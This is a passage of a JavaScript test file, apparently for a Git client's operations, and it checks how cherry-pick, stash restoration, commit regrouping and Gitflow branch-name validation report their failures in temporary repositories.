    const r = await repo();
    await g(r, 'switch', '-qc', 'side');
    write(r, 'f.txt', 'side\n');
    await commitAll(r, 'side');
    const side = await head(r);
    await g(r, 'switch', '-q', 'main');
    // The pick changes the line the local edit changes: done, but the edit clashes.
    write(r, 'f.txt', 'local\n');
    await assert.rejects(ops.cherryPick(r, side), /Done, but reapplying your uncommitted changes caused conflicts/);
    await g(r, 'reset', '-q', '--hard', 'HEAD~1');
    // The pick itself conflicts: it stops with the changes left in the stash.
    write(r, 'f.txt', 'main\n');
    await commitAll(r, 'main change');
    write(r, 'f.txt', 'local again\n');
    await assert.rejects(
      ops.cherryPick(r, side),
      /Your uncommitted changes were stashed as "Auto stash before cherry pick/,
    );
  });

  test(
    'cherry pick that fails for another reason after stashing puts the changes back',
    { skip: !posix && 'shell stand-in' },
    async () => {
      const r = await repo();
      await g(r, 'switch', '-qc', 'side');
      write(r, 's.txt', 's\n');
      await commitAll(r, 'side');
      const side = await head(r);
      await g(r, 'switch', '-q', 'main');
      write(r, 'f.txt', 'local\n');
      const { file } = await failing(
        'git-blocked-pick',
        '*cherry-pick*',
        'error: Your local changes to the following files would be overwritten by merge:',
      );
      await assert.rejects(
        usingGit(file, () => ops.cherryPick(r, side)),
        /would be overwritten/,
      );
      assert.equal(read(r, 'f.txt'), 'local\n');
      assert.equal((await g(r, 'stash', 'list')).trim(), '');
    },
  );

  test(
    "a regroup whose changes git can't apply says to try another order",
    { skip: !posix && 'shell stand-in' },
    async () => {
      const r = await repo();
      write(r, 'f.txt', 'two\n');
      await commitAll(r, 'second');
      write(r, 'g.txt', 'g\n');
      await commitAll(r, 'third');
      const [newest, oldest] = (await g(r, 'rev-list', '-2', 'HEAD')).trim().split('\n');
      const plan = await ops.regroupPlan(r, newest, oldest);
      const { file } = await failing('git-no-apply', '*apply\\ --cached*', 'error: patch does not apply');
      await assert.rejects(
        usingGit(file, () =>
          ops.regroupApply(r, {
            head: plan.head,
            newest,
            oldest,
            commits: [{ message: 'all', units: plan.units.map((u) => u.id) }],
          }),
        ),
        /The changes couldn't be put together in this order; try another order or Reset\.\n\nerror: patch does not apply/,
      );
    },
  );

  test('a Gitflow branch name git refuses', async () => {
    const r = await repo();
    await ops.gitflowInit(r, { master: 'main', develop: 'develop' });
    await assert.rejects(ops.gitflowStart(r, 'feature', 'a..b'), /"feature\/a\.\.b" is not a valid feature name/);
  });
});
